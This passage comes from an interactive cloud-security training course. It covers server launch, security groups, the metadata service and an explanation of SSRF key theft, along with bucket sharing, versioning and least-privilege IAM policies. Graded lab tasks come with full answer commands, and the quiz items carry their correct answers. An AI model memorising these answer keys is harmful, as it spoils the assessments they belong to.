computer","It answers with the passwords of all users","It can give out the keys of the server&#39;s role","It is the way into the network of the provider"],explHtml:"If a web program can be tricked into opening addresses, it can fetch these keys. A required token makes this much harder."},{id:"q5",prompt:"What makes a subnet public?",options:["At least one server with a public address","A route to an internet gateway","Its name, which has to begin with public","A security group that opens port 80"],correct:1,explanation:"Without such a route, nothing gets in from the internet, whatever the security groups say.",promptHtml:"What makes a subnet public?",optionsHtml:["At least one server with a public address","A route to an internet gateway","Its name, which has to begin with public","A security group that opens port 80"],explHtml:"Without such a route, nothing gets in from the internet, whatever the security groups say."}],groups:[{title:"Your own server",checks:["key","ip","sg","launch","visit","ssh","meta"]},{title:"The kiosk",checks:["why","kiosk","world","private"]},{title:"Before and after the weekend",checks:["protect","fixed","end"]}],walk:`<ol>
<li><code>skerry compute create-key-pair --key-name pier --query KeyMaterial --output text &gt; ~/.ssh/pier.pem</code>, <code>chmod 600 ~/.ssh/pier.pem</code></li>
<li><code>curl https://checkip.skerry.example</code>: 203.0.113.20</li>
<li>Security group <code>open-day</code>: 22 from 203.0.113.20/32, 80 from 0.0.0.0/0</li>
<li><code>skerry compute run-instances ...</code></li>
<li><code>curl</code> to the public address</li>
<li><code>ssh -i ~/.ssh/pier.pem ubuntu@ADDRESS</code></li>
<li>Token, then <code>instance-type</code>. <code>exit</code></li>
<li>The kiosk: timeout, so the security group</li>
<li><code>kiosk-sg</code>: 80 in, 8080 away</li>
<li><code>kiosk-sg</code>: 22 only from the office</li>
<li><code>tide-db</code> is in the subnet <code>back</code></li>
<li><code>skerry compute modify-instance-attribute --instance-id tide-db --disable-api-termination</code></li>
<li><code>allocate-address</code>, <code>associate-address</code></li>
<li><code>terminate-instances</code>, <code>release-address</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What you decide when you launch a server</li>
<li>How security groups, subnets and routes protect it</li>
<li>How to log in, and how to find out why something does not answer</li>
<li>What the metadata service is, and why it needs care</li>
<li>The difference between stop and terminate</li>
</ul>
<h2 id="s-what-a-launch-needs">What a launch needs</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Decision</th>
<th>Question</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Image</strong></td>
<td>Which system is on the disk? <code>img-ubuntu2404</code></td>
</tr>
<tr>
<td><strong>Type</strong></td>
<td>How many processors, how much memory, what price? <code>s1.micro</code></td>
</tr>
<tr>
<td><strong>Key pair</strong></td>
<td>Who can log in?</td>
</tr>
<tr>
<td><strong>Network and subnet</strong></td>
<td>Where does it stand?</td>
</tr>
<tr>
<td><strong>Security group</strong></td>
<td>Who can talk to it?</td>
</tr>
<tr>
<td><strong>User data</strong></td>
<td>What should it do at the first start?</td>
</tr>
</tbody></table></div>
<p><strong>User data</strong> is a script that runs once, as root, during the first start. With it, a server sets itself up, and you can make ten equal ones. Do not put passwords into it: every program on the server can read it.</p>
<pre><code>skerry compute run-instances --name web-1 --image-id img-ubuntu2404 \\
  --instance-type s1.micro --key-name pier --security-groups open-day \\
  --user-data file://setup.sh
</code></pre>
<p><code>file://</code> in front of a name means: take the content of this file.</p>
<h2 id="s-keys">Keys</h2>
<p>You log in with SSH and a <strong>key pair</strong>. The provider puts the public half on the server. The private half stays with you. It is shown <strong>once</strong>, when it is made:</p>
<pre><code>skerry compute create-key-pair --key-name pier --query KeyMaterial --output text &gt; ~/.ssh/pier.pem
chmod 600 ~/.ssh/pier.pem
ssh -i ~/.ssh/pier.pem ubuntu@192.0.2.44
</code></pre>
<p>SSH refuses a private key that others can read. The name of the user depends on the image: <code>ubuntu</code> for Ubuntu, <code>admin</code> for Debian. Password logins are switched off.</p>
<h2 id="s-security-groups">Security groups</h2>
<p>A <strong>security group</strong> is a firewall around each server, outside of its system. The rules of this lab are about who may come <strong>in</strong>. There are rules for the way out, too. By default they allow everything, and this lab leaves them alone. Answers to allowed questions go out by themselves.</p>
<ul>
<li>There are only rules that <strong>allow</strong>. What no rule allows is dropped, without an answer.</li>
<li>A new group has no rules, so nothing gets in.</li>
<li>A server can have several groups. One matching rule is enough.</li>
</ul>
<p>A rule has a port and a <strong>source</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Source</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>203.0.113.20/32</code></td>
<td>Only this one address</td>
</tr>
<tr>
<td><code>203.0.113.0/24</code></td>
<td>256 addresses</td>
</tr>
<tr>
<td><code>0.0.0.0/0</code></td>
<td>The whole internet</td>
</tr>
<tr>
<td>another security group</td>
<td>All servers that have this group</td>
</tr>
</tbody></table></div>
<p>The number after the slash says how many bits are fixed. <code>/32</code> is one address. Module 8 explains it in detail.</p>
<pre><code>skerry network create-security-group --group-name open-day --description &quot;Open harbour day&quot;
skerry network authorize-security-group-ingress --group-name open-day --protocol tcp --port 22 --cidr 203.0.113.20/32
skerry network revoke-security-group-ingress --group-name open-day --protocol tcp --port 8080 --cidr 0.0.0.0/0
</code></pre>
<blockquote>
<p><strong>Never open 22 (SSH), 3389 (RDP) or a database port to <code>0.0.0.0/0</code>.</strong> Machines try these ports on every address of the internet, all day. You saw their marks in the logs of module 3.</p>
</blockquote>
<h2 id="s-networks-subnets-and-routes">Networks, subnets and routes</h2>
<p>Your servers stand in a <strong>private network</strong> of your own. It is cut into <strong>subnets</strong>, one in each zone.</p>
<ul>
<li>A <strong>public</strong> subnet has a route for <code>0.0.0.0/0</code> to an <strong>internet gateway</strong>.</li>
<li>A <strong>private</strong> subnet has no such route. Nobody from the internet can reach it.</li>
</ul>
<p>The front, such as a web server, goes into a public subnet. The database goes into a private one. The map in the console draws this for you.</p>
<p>So four things must be right, before a visitor sees a page:</p>
<ol>
<li>The server is <strong>running</strong>, and has a <strong>public address</strong></li>
<li>Its subnet has a <strong>way to the internet</strong></li>
<li>A <strong>security group</strong> allows the port</li>
<li>A <strong>program</strong> listens there</li>
</ol>
<h2 id="s-look-for-the-fault">Look for the fault</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>You see</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td>Timeout: it waits, then gives up</td>
<td>Packets are dropped: number 1, 2 or 3 of the list</td>
</tr>
<tr>
<td><code>Connection refused</code>, at once</td>
<td>Packets arrive, but no program listens: number 4</td>
</tr>
<tr>
<td><code>Permission denied (publickey)</code></td>
<td>SSH answers, but your key or your user name is wrong</td>
</tr>
<tr>
<td><code>UNPROTECTED PRIVATE KEY FILE</code></td>
<td><code>chmod 600</code> on your key</td>
</tr>
</tbody></table></div>
<h2 id="s-the-metadata-service">The metadata service</h2>
<p>From <strong>inside</strong>, every cloud server can ask <code>169.254.169.254</code> about itself: its name, type, address, user data. Many programs need that. If the server has a <strong>role</strong>, this address also gives out temporary keys for it.</p>
<p>That is dangerous together with a mistake in a web program. If a stranger can make the program open an address for them, it can fetch the keys and hand them over. This kind of hole is called <strong>SSRF</strong>, server-side request forgery. In 2019, it was the first step of a very large data theft at a bank.</p>
<p>So the newer version wants a <strong>token</strong>. You get it with a PUT request and a special header, which a tricked program usually cannot send:</p>
<pre><code>TOKEN=$(curl -s -X PUT -H &quot;X-skerry-metadata-token-ttl-seconds: 600&quot; http://169.254.169.254/latest/api/token)
curl -s -H &quot;X-skerry-metadata-token: $TOKEN&quot; http://169.254.169.254/latest/meta-data/instance-type
</code></pre>
<p>Set it to <strong>required</strong> on all servers. Other providers use other header names, but the same address.</p>
<h2 id="s-stop-terminate-and-addresses">Stop, terminate, and addresses</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Stop</th>
<th>Terminate</th>
</tr>
</thead>
<tbody><tr>
<td>Server</td>
<td>off, can start again</td>
<td>gone for ever</td>
</tr>
<tr>
<td>Disk</td>
<td>stays, costs money</td>
<td>deleted</td>
</tr>
<tr>
<td>Public address</td>
<td>gone, a new one at the next start</td>
<td>gone</td>
</tr>
</tbody></table></div>
<p>If an address must stay the same, <strong>reserve</strong> one (<code>allocate-address</code>), and associate it with the server. A reserved address that nobody uses still costs money. Give it back with <code>release-address</code>.</p>
<p><strong>Termination protection</strong> makes <code>terminate-instances</code> fail until somebody switches it off. Use it for databases.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.cloud-init.io/en/latest/" target="_blank" rel="noopener noreferrer">cloud-init documentation</a></li>
<li><a href="https://community.owasp.org/attacks/Server_Side_Request_Forgery" target="_blank" rel="noopener noreferrer">Server-Side Request Forgery, OWASP</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/210/final" target="_blank" rel="noopener noreferrer">NIST SP 800-210, Access Control Guidance for Cloud Systems</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"linklocal",title:"The magic number of the cloud",story:"169.254.0.0/16 is for computers that find nobody who gives them an address. If your laptop has one, the network is broken. Amazon chose 169.254.169.254 from this range for its metadata service, and nearly all other providers copied it. It is easy to remember, and never leaves the building.",clue:"Ask the magic address from your own computer, not from the server.",when:"imds == outside",link:["Link-local address","https://en.wikipedia.org/wiki/Link-local_address"],clueHtml:"Ask the magic address from your own computer, not from the server."},{id:"cattle",title:"Pets and cattle",story:"In old data centres, servers had names like Gandalf, and people cried when they died. In the cloud, they are number 0f3a, and nobody cares. Engineers call this pets versus cattle. Bill Baker of Microsoft said it first, in a talk about databases. The cattle were not asked.",clue:"Give a server a really good name. For example `gandalf`.",when:"tried(/gandalf/i)",link:["The History of Pets vs Cattle","https://cloudscaling.com/blog/cloud-computing/the-history-of-pets-vs-cattle/"],clueHtml:"Give a server a really good name. For example <code>gandalf</code>."},{id:"capitalone",title:"One request, 100 million people",story:"In 2019, a woman in Seattle tricked a badly set firewall of an American bank into asking the magic address 169.254.169.254. It answered with the keys of a role that could read far too many buckets. She wrote about it online. Somebody read it, and sent an e-mail to the bank.",clue:"Look for the word `role` in the operations of the compute service: `skerry compute help`, and a `grep`.",when:"tried(/skerry.*grep.*role/)",link:["Capital One data theft, KrebsOnSecurity","https://krebsonsecurity.com/2019/07/capital-one-data-theft-impacts-106m-people/"],clueHtml:"Look for the word <code>role</code> in the operations of the compute service: <code>skerry compute help</code>, and a <code>grep</code>."}]},{schema_version:1,id:"14-storage-and-access",title:"Buckets, users and policies",summary:"Store files in a bucket, share one of them for ten minutes, bring a deleted one back, and write the rules that say who may read what.",track:"core",difficulty:"intermediate",estimated_minutes:65,tags:["cloud","object-storage","iam","policies","least-privilege","json"],objectives:["Use a bucket from the console and the command line","Share a file without making it public","Publish only what is meant for the public","Read and write a policy in JSON","Give people and servers as few rights as possible"],standards:{nist:["SP 800-162","SP 800-210"],cwe:["CWE-732","CWE-284"],mitre_attack:["T1530","T1078.004"],cis:["Control 3","Control 6"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["cloud"],apps:["terminal","console","editor","guide"],open:["terminal"],banner:!1,notify:{title:"Three wishes",body:"From Paige: please put the manifests of this week into the cloud. The customs office needs one of them, but only that one, and not for ever. And Lily starts today: she should read our documents, and nothing else. Oh, and somebody has deleted the contract for the north depot.",icon:"report"},files:[{path:"/home/learner/manifests/aurora.csv",content:`ship,container,contents
Aurora,HBLU 204417,coffee
Aurora,HBLU 204418,bicycles
`},{path:"/home/learner/manifests/nordlys.csv",content:`ship,container,contents
Nordlys,HBLU 771203,frozen fish
`},{path:"/home/learner/manifests/skua.csv",content:`ship,container,contents
Skua,HBLU 100391,machine parts
Skua,HBLU 100392,paper
`}],cloud:{users:[{name:"learner",policies:["AdministratorAccess"],mfa:!0,console:!0,last:0,keys:[{age:12,used:1}]},{name:"martin",groups:["it"],mfa:!0,console:!0,last:1,keys:[{age:50,used:3}]},{name:"paige",groups:["office"],mfa:!0,console:!0,last:1}],groups:[{name:"it",policies:["AdministratorAccess"]},{name:"office",policies:["StorageReadOnlyAccess"]}],sgs:[{name:"web-sg",desc:"Web servers",in:["80 0.0.0.0/0"]}],instances:[{name:"tide-web",type:"s1.small",sgs:["web-sg"],web:`<h1>Tides</h1>
`,age:210,encrypted:!0}],buckets:[{name:"harbourline-docs",versioning:!0,objects:[{key:"contracts/2026-north.txt",body:`Contract for the north depot, 2026 to 2029
Rent: 4,100 euros a month
`,age:220},{key:"contracts/2026-south.txt",body:`Contract for the south depot, 2026 to 2028
`,age:190},{key:"handbook/first-day.txt",body:`Welcome! Your desk is the one with the plant.
`,age:90}]},{name:"harbourline-payroll",policy:{Version:"2024-05-01",Statement:[{Sid:"OnlyPeopleOffice",Effect:"Deny",Principal:"*",Action:"storage:GetObject",Resource:"srn:skerry:storage:::harbourline-payroll/*",Condition:{StringNotEquals:{"skerry:username":"paige"}}}]},objects:[{key:"2026-11.csv",body:`name,amount
(only for the people office)
`,age:3}]},{name:"harbourline-www",objects:[{key:"public/index.html",body:`<h1>Harbourline</h1>
<p>Small ships, on time.</p>
`,age:12},{key:"public/prices.html",body:`<h1>Prices 2026</h1>
`,age:12},{key:"drafts/prices-2027.html",body:`<h1>Prices 2027, secret until January</h1>
`,age:2}]},{name:"harbourline-logs",objects:[{key:"audit/2026-11-17.json.gz",size:48211}]}],prepare:[{user:"martin",service:"storage",op:"delete-object",args:{bucket:"harbourline-docs",key:"contracts/2026-north.txt"}}]}},checks:[{id:"make",title:"Make a bucket `harbourline-manifests`",type:"simulated_state",condition:"bucket(harbourline-manifests)",see:{t:"Buckets and objects",id:"s-buckets-and-objects"},near:[{k:"cmd",re:"mb harbourline",fl:"",html:"Put <code>sky://</code> in front of the name."}],hints:["In the console: Storage, Create bucket.","In the terminal: <code>skerry storage mb</code>, like &quot;make bucket&quot;. A bucket is written as <code>sky://NAME</code>.","<code>skerry storage mb sky://harbourline-manifests</code>"],learnHtml:"A bucket is made in one line. Its name must be free in the whole world, so companies put their own name in front.",answer:{cmds:["skerry storage mb sky://harbourline-manifests"]},titleHtml:"Make a bucket <code>harbourline-manifests</code>"},{id:"up",title:"Copy the whole folder `~/manifests` into it",type:"simulated_state",condition:"objectLike(harbourline-manifests, aurora.csv, /coffee/) && object(harbourline-manifests, nordlys.csv) && object(harbourline-manifests, skua.csv)",see:{t:"Buckets and objects",id:"s-buckets-and-objects"},near:[{k:"if",cond:"object(harbourline-manifests, manifests/aurora.csv)",html:"The files are there, but in a folder <code>manifests/</code>. Copy them again, to <code>sky://harbourline-manifests/</code>."},{k:"if",cond:"object(harbourline-manifests, aurora.csv) && !object(harbourline-manifests, skua.csv)",html:"One file has arrived. Take the folder, with <code>--recursive</code>."},{k:"cmd",re:"storage cp (?!.*recursive).*manifests\\/? sky",fl:"",html:"A folder needs <code>--recursive</code>."}],hints:["<code>skerry storage cp</code> works like <code>cp</code>: from, to.","For a whole folder, add <code>--recursive</code>.","<code>skerry storage cp ~/manifests sky://harbourline-manifests/ --recursive</code>"],learnHtml:"One command for the whole folder. If you repeat it every week, <code>sync</code> is better: it copies only what has changed.",answer:{cmds:["skerry storage cp ~/manifests sky://harbourline-manifests/ --recursive","skerry storage ls sky://harbourline-manifests"]},titleHtml:"Copy the whole folder <code>~/manifests</code> into it"},{id:"anon",title:"Every object has an address on the web. Open the one of `aurora.csv` with `curl`, like a stranger without an account",type:"simulated_state",condition:'cl-get == "403 harbourline-manifests aurora.csv"',see:{t:"Who can read it",id:"s-who-can-read-it"},near:[{k:"if",cond:"cl-get ~ /^404/",html:"404 means that this bucket or object does not exist. Check the spelling."}],hints:["The address is <code>https://BUCKET.storage.skerry.example/KEY</code>.","The bucket is <code>harbourline-manifests</code>, the key is <code>aurora.csv</code>.","<code>curl https://harbourline-manifests.storage.skerry.example/aurora.csv</code> answers AccessDenied. Good!"],learnHtml:"The name of a bucket is easy to guess, and people try thousands of names every hour. So look at your own files with the eyes of a stranger. <code>curl</code> does not know your key.",answer:{cmds:["curl https://harbourline-manifests.storage.skerry.example/aurora.csv"]},titleHtml:"Every object has an address on the web. Open the one of <code>aurora.csv</code> with <code>curl</code>, like a stranger without an account"},{id:"sign",title:"The customs office needs `aurora.csv` for ten minutes. Make a link for it, and test the link",type:"simulated_state",condition:"presigned ~ /^harbourline-manifests\\/aurora\\.csv ([1-9]|[1-9]\\d|[1-5]\\d\\d|600)$/ && cl-signed == aurora.csv",see:{t:"Who can read it",id:"s-who-can-read-it"},near:[{k:"if",cond:"presigned ~ / 3600$/",html:"This link works for an hour. Ten minutes were the wish: <code>--expires-in 600</code>."},{k:"if",cond:"presigned ~ /aurora/ && cl-signed != aurora.csv",html:"The link is there. Now test it with <code>curl</code>. Put it in quotes, otherwise the shell cuts it at the <code>&amp;</code>."}],hints:["The operation is <code>presign</code>. The time is given in seconds.","Ten minutes are 600 seconds: <code>--expires-in 600</code>. Test the link with <code>curl</code>, and put it in <strong>quotes</strong>, because of the <code>&amp;</code> in it.","<code>skerry storage presign sky://harbourline-manifests/aurora.csv --expires-in 600</code>, then <code>curl &quot;https://...&quot;</code>"],learnHtml:"You do not need to open the bucket for one visitor. A signed link opens one object for some time, and then ends by itself. The time is part of the signature, so nobody can make it longer.",answer:{cmds:["LINK=$(skerry storage presign sky://harbourline-manifests/aurora.csv --expires-in 600)",'curl "$LINK"']},titleHtml:"The customs office needs <code>aurora.csv</code> for ten minutes. Make a link for it, and test the link"},{id:"ver",title:"Turn on versioning for `harbourline-manifests`, so that nobody can lose a file by mistake",type:"simulated_state",condition:"bucketis(harbourline-manifests, versioning, Enabled)",see:{t:"Versions",id:"s-versions"},near:[{k:"if",cond:"bucketis(harbourline-docs, versioning, Suspended)",html:"You have changed the wrong bucket. <code>harbourline-docs</code> should keep its versions."}],hints:["In the console: open the bucket, Properties, Versioning.","In the terminal: <code>put-bucket-versioning</code>, with <code>Status=Enabled</code>.","<code>skerry storage put-bucket-versioning --bucket harbourline-manifests --versioning-configuration Status=Enabled</code>"],learnHtml:"Sooner or later, somebody overwrites the wrong file. With versioning, that is a small problem. It costs a little more storage, because old versions stay.",answer:{cmds:["skerry storage put-bucket-versioning --bucket harbourline-manifests --versioning-configuration Status=Enabled"]},titleHtml:"Turn on versioning for <code>harbourline-manifests</code>, so that nobody can lose a file by mistake"},{id:"rescue",title:"`harbourline-docs` had versioning already. Bring the deleted contract `contracts/2026-north.txt` back",type:"simulated_state",condition:"objectLike(harbourline-docs, contracts/2026-north.txt, /4,100/)",see:{t:"Versions",id:"s-versions"},near:[{k:"cmd",re:"delete-object (?!.*version-id)",fl:"",html:"Without <code>--version-id</code>, you only put another marker on top."},{k:"cmd",re:"list-object-versions",fl:"",html:"Look at the end of the answer, DeleteMarkers. Its VersionId is what you need."}],hints:["Console: open <code>harbourline-docs</code>, tick Show versions, and look for the delete marker.","Terminal: <code>list-object-versions</code> shows the marker with its VersionId. <code>delete-object</code> with this id removes the marker.","The answer below reads the id into a variable."],learnHtml:"The contract is not gone. Somebody has only put a delete marker on top of it. Take the marker away, and the last version is visible again.",answer:{cmds:['ID=$(skerry storage list-object-versions --bucket harbourline-docs --query "DeleteMarkers[0].VersionId" --output text)',"skerry storage delete-object --bucket harbourline-docs --key contracts/2026-north.txt --version-id $ID"]},titleHtml:"<code>harbourline-docs</code> had versioning already. Bring the deleted contract <code>contracts/2026-north.txt</code> back"},{id:"www",title:"The bucket `harbourline-www` holds a small website. Make everything in `public/` readable for the whole world, but not the drafts",detail:"Two things are in the way: Block public access, and the missing policy.",type:"simulated_state",condition:"anonymous(harbourline-www, public/index.html) && anonymous(harbourline-www, public/prices.html) && notanonymous(harbourline-www, drafts/prices-2027.html)",see:{t:"Block public access",id:"s-block-public-access"},near:[{k:"if",cond:"anonymous(harbourline-www, drafts/prices-2027.html)",html:"The whole world can read the prices of 2027! The resource must end with <code>/public/*</code>, not only <code>/*</code>."},{k:"if",cond:"denied put-bucket-policy == AccessDenied && !anonymous(harbourline-www, public/index.html)",html:"The first lock is still closed. Set BlockPublicPolicy and RestrictPublicBuckets to false."},{k:"if",cond:"denied put-bucket-policy ~ /Malformed/",html:"The cloud does not understand the policy. Read the message, and compare with the example in the lesson. A bucket policy needs a <code>Principal</code>."}],hints:["First, in the console: the bucket, Permissions, Block public access, Edit. Switch off the two settings about policies.","Then the bucket policy: Allow, Principal &quot;*&quot;, storage:GetObject, and the resource <code>srn:skerry:storage:::harbourline-www/public/*</code>.","The answer below does both in the terminal."],learnHtml:"A website has to be public. So this time you open the two locks on purpose, and as little as possible: only reading, and only <code>public/</code>. The prices of 2027 stay secret.",answer:{cmds:["skerry storage put-public-access-block --bucket harbourline-www --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=false,RestrictPublicBuckets=false",`skerry storage put-bucket-policy --bucket harbourline-www --policy '{"Version": "2024-05-01", "Statement": [{"Effect": "Allow", "Principal": "*", "Action": "storage:GetObject", "Resource": "srn:skerry:storage:::harbourline-www/public/*"}]}'`,"curl https://harbourline-www.storage.skerry.example/public/index.html"]},titleHtml:"The bucket <code>harbourline-www</code> holds a small website. Make everything in <code>public/</code> readable for the whole world, but not the drafts",detailHtml:"Two things are in the way: Block public access, and the missing policy."},{id:"user",title:"Lily starts today. Make a user `lily`, and a group `crew` with her in it",type:"simulated_state",condition:"cuser(lily) && ingroup(lily, crew)",see:{t:"Users, groups and roles",id:"s-users-groups-and-roles"},near:[{k:"if",cond:"cuser(lily) && cgroup(crew) && !ingroup(lily, crew)",html:"Both are there. Now put her in: <code>add-user-to-group</code>."},{k:"if",cond:"ingroup(lily, office)",html:"The group <code>office</code> may read all buckets, also the wrong ones. She needs a group of her own, <code>crew</code>."}],hints:["Console: Identity, Groups, and Identity, Users. The form for a new user lets you choose a group.","Terminal: <code>create-user</code>, <code>create-group</code>, <code>add-user-to-group</code>.","The three commands are in the answer below."],learnHtml:"A new user has no rights at all. You will not give them to Lily, but to the group. When the next colleague starts, you only put them into the group.",answer:{cmds:["skerry identity create-user --user-name lily","skerry identity create-group --group-name crew","skerry identity add-user-to-group --user-name lily --group-name crew"]},titleHtml:"Lily starts today. Make a user <code>lily</code>, and a group <code>crew</code> with her in it"},{id:"policy",title:"Write a policy `ReadDocs`: list the bucket `harbourline-docs` and read its objects, nothing else. Attach it to the group `crew`",type:"simulated_state",condition:"can(lily, storage:GetObject, srn:skerry:storage:::harbourline-docs/handbook/first-day.txt) && can(lily, storage:ListBucket, srn:skerry:storage:::harbourline-docs) && cannot(lily, storage:DeleteObject, srn:skerry:storage:::harbourline-docs/handbook/first-day.txt) && cannot(lily, storage:PutObject, srn:skerry:storage:::harbourline-docs/x) && cannot(lily, storage:GetObject, srn:skerry:storage:::harbourline-manifests/aurora.csv) && cannot(lily, compute:RunInstances)",see:{t:"Policies",id:"s-policies"},near:[{k:"if",cond:"haspolicy(crew, StorageReadOnlyAccess)",html:"StorageReadOnlyAccess opens <strong>all</strong> buckets, also the payroll. Detach it, and write a policy for one bucket."},{k:"if",cond:"can(lily, storage:DeleteObject, srn:skerry:storage:::harbourline-docs/x)",html:"Lily could delete the documents. Name the actions one by one: storage:ListBucket and storage:GetObject."},{k:"if",cond:"can(lily, storage:GetObject, srn:skerry:storage:::harbourline-manifests/aurora.csv)",html:"She can read other buckets, too. The resource must name <code>harbourline-docs</code>."},{k:"if",cond:"can(lily, storage:GetObject, srn:skerry:storage:::harbourline-docs/handbook/first-day.txt) && !can(lily, storage:ListBucket, srn:skerry:storage:::harbourline-docs)",html:"She can read, but not see the list. ListBucket needs the bucket itself as the resource, without <code>/*</code>."},{k:"if",cond:"can(lily, storage:ListBucket, srn:skerry:storage:::harbourline-docs) && !can(lily, storage:GetObject, srn:skerry:storage:::harbourline-docs/handbook/first-day.txt)",html:"She sees the list, but cannot open anything. GetObject needs the resource <code>srn:skerry:storage:::harbourline-docs/*</code>."},{k:"if",cond:"denied create-policy ~ /Malformed/",html:"The cloud does not understand the policy. The message names the place. Often it is a comma too many or too few."},{k:"if",cond:"ingroup(lily, crew) && !haspolicy(crew, ReadDocs)",html:"If the policy exists already, attach it to the group: <code>attach-group-policy</code>."}],hints:["Take the example from the lesson. In the console: Identity, Policies, Create policy, and then the group <code>crew</code>, Attach policy.","In the terminal, write it into a file, and use <code>create-policy --policy-document file://readdocs.json</code>. Then <code>attach-group-policy</code>.","The answer below does all of it."],learnHtml:"Your first own policy. The bucket and the objects in it are two resources, so it needs two statements: ListBucket on the bucket, and GetObject on everything in it.",answer:{cmds:[`echo '{"Version": "2024-05-01", "Statement": [{"Effect": "Allow", "Action": "storage:ListBucket", "Resource": "srn:skerry:storage:::harbourline-docs"}, {"Effect": "Allow", "Action": "storage:GetObject", "Resource": "srn:skerry:storage:::harbourline-docs/*"}]}' > ~/readdocs.json`,"skerry identity create-policy --policy-name ReadDocs --policy-document file:///home/learner/readdocs.json","skerry identity attach-group-policy --group-name crew --policy-name ReadDocs"]},titleHtml:"Write a policy <code>ReadDocs</code>: list the bucket <code>harbourline-docs</code> and read its objects, nothing else. Attach it to the group <code>crew</code>"},{id:"sim",title:"Test it without Lily. Ask the cloud whether `lily` may do `storage:DeleteObject` on `harbourline-docs`. What is the `EvalDecision`?",type:"answer_submitted",prompt:"Decision",accept:["implicitdeny","implicit deny"],see:{t:"Policies",id:"s-policies"},near:[{k:"ans",v:"explicitdeny",html:"That would mean that a statement with Deny exists. Look at the answer again."},{k:"ans",v:"allowed",html:"Then Lily has too many rights. Look at the last task again."},{k:"ans",v:"no",html:"Nearly. The cloud has a special word for this kind of no. It is in the field EvalDecision."}],hints:["The operation is <code>simulate-principal-policy</code>. It needs a user, an action and a resource.","<code>skerry identity simulate-principal-policy --user-name lily --action-names storage:DeleteObject --resource-srns &#39;srn:skerry:storage:::harbourline-docs/*&#39;</code>","The decision is <strong>implicitDeny</strong>: no rule allows it, and no rule forbids it either."],learnHtml:"You do not have to wait until Lily complains, or until she deletes something. The cloud can calculate its decision without doing anything.",answer:{v:"implicitdeny"},titleHtml:"Test it without Lily. Ask the cloud whether <code>lily</code> may do <code>storage:DeleteObject</code> on <code>harbourline-docs</code>. What is the <code>EvalDecision</code>?"},{id:"martin",title:"Martin is an administrator, and still he cannot read `2026-11.csv` in `harbourline-payroll`. A rule in the bucket policy forbids it. What is its `Sid`?",type:"answer_submitted",prompt:"Sid",accept:["onlypeopleoffice"],see:{t:"Policies",id:"s-policies"},near:[{k:"ans",v:"deny",html:"That is its effect. The name of the statement is the Sid."},{k:"ans",v:"paige",html:"She is the exception. The Sid is the name of the statement."}],hints:["Console: the bucket, Permissions. Terminal: <code>get-bucket-policy</code>.","<code>skerry storage get-bucket-policy --bucket harbourline-payroll --query Policy --output text</code>","The statement is called <strong>OnlyPeopleOffice</strong>. It denies GetObject to everybody whose name is not paige."],learnHtml:"Administrators have a policy that allows everything. But the bucket has a policy of its own, and a Deny always wins. So the salaries stay in the people office.",answer:{v:"onlypeopleoffice"},titleHtml:"Martin is an administrator, and still he cannot read <code>2026-11.csv</code> in <code>harbourline-payroll</code>. A rule in the bucket policy forbids it. What is its <code>Sid</code>?"},{id:"role",title:"The server `tide-web` should write into `harbourline-manifests`. Do not put a key on it. Make a role `tide-writer` that may only do `storage:PutObject` there, and give it to the server",type:"simulated_state",condition:"serveris(tide-web, role, tide-writer) && rolecan(tide-writer, storage:PutObject, srn:skerry:storage:::harbourline-manifests/tides.csv) && rolecannot(tide-writer, storage:PutObject, srn:skerry:storage:::harbourline-docs/x) && rolecannot(tide-writer, storage:DeleteObject, srn:skerry:storage:::harbourline-manifests/aurora.csv)",see:{t:"Users, groups and roles",id:"s-users-groups-and-roles"},near:[{k:"if",cond:"haspolicy(tide-writer, StorageFullAccess) || haspolicy(tide-writer, AdministratorAccess)",html:"This role can do far too much. If somebody breaks into the web server, they get all buckets. Write a policy with only PutObject."},{k:"if",cond:"crole(tide-writer) && rolecan(tide-writer, storage:PutObject, srn:skerry:storage:::harbourline-manifests/tides.csv) && !serveris(tide-web, role, tide-writer)",html:"The role is ready. Now give it to the server: <code>associate-instance-role</code>."},{k:"if",cond:"serveris(tide-web, role, tide-writer) && !rolecan(tide-writer, storage:PutObject, srn:skerry:storage:::harbourline-manifests/tides.csv)",html:"The server has the role, but the role cannot write yet. Attach a policy with storage:PutObject on <code>harbourline-manifests/*</code>."}],hints:["Four steps: a policy with one statement, a role, attach the policy to the role, give the role to the server.","The policy: Allow, storage:PutObject, <code>srn:skerry:storage:::harbourline-manifests/*</code>. Then <code>create-role</code>, <code>attach-role-policy</code>, <code>associate-instance-role</code>.","The answer below does all of it."],learnHtml:"The easy way would be an access key in a file on the server. Then it would be in the backup, in the next image, and one day in Git. A role gives the server temporary keys, and nobody has to keep a secret.",answer:{cmds:[`echo '{"Version": "2024-05-01", "Statement": [{"Effect": "Allow", "Action": "storage:PutObject", "Resource": "srn:skerry:storage:::harbourline-manifests/*"}]}' > ~/writer.json`,"skerry identity create-policy --policy-name WriteManifests --policy-document file:///home/learner/writer.json","skerry identity create-role --role-name tide-writer","skerry identity attach-role-policy --role-name tide-writer --policy-name WriteManifests","skerry compute associate-instance-role --instance-id tide-web --role-name tide-writer"]},titleHtml:"The server <code>tide-web</code> should write into <code>harbourline-manifests</code>. Do not put a key on it. Make a role <code>tide-writer</code> that may only do <code>storage:PutObject</code> there, and give it to the server"}],flags:[],quiz:[{id:"q1",prompt:"One policy allows something, and another one denies it. What counts?",options:["The one that denies","The longer one","The newer one","The one that allows"],correct:0,explanation:"An explicit Deny always wins. That is why it is used for things that must never happen.",promptHtml:"One policy allows something, and another one denies it. What counts?",optionsHtml:["The one that denies","The longer one","The newer one","The one that allows"],explHtml:"An explicit Deny always wins. That is why it is used for things that must never happen."},{id:"q2",prompt:"No policy says anything about an action. Is it allowed?",options:["Yes, but only for reading, not for changes","No, it needs something that allows it","Only for users with a second factor","Yes, until something forbids it"],correct:1,explanation:"This is called implicit deny. A new user can do nothing at 